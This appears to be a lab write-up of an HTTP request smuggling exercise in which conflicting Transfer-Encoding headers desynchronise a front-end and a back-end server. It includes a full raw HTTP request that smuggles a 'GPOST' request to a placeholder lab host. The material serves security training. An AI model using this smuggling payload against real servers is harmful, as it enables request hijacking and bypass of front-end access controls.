# HTTP request smuggling, obfuscating the TE header

## 1. Lab Overview

The front-end and back-end handle duplicate transfer-encoding headers differently. The front-end rejects methods other than `GET` and `POST`, while the back-end can be desynchronized so that the next request appears to use the method `GPOST`.

## 2. Objective

Obfuscate the transfer-encoding headers so the two servers disagree about request framing, then smuggle a request whose method begins with `G`.

## 3. Walkthrough

### Prepare the HTTP/1 request

Send a request to `/` to Repeater, switch to HTTP/1.1, and configure the request so the content length is not updated automatically.

![Initial obfuscated TE request](img/1.png)

### Add the duplicate header

Include a valid chunked transfer header and an additional obfuscated transfer-encoding value. The differing header handling lets the front-end and back-end select different framing rules:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Length: 4
Transfer-Encoding: chunked
Transfer-encoding: cow

26
GPOST / HTTP/1.1
Content-Length: 10

0
```

![Duplicate transfer-encoding headers](img/2.png)

The back-end interprets the queued request as `GPOST`, satisfying the lab condition.
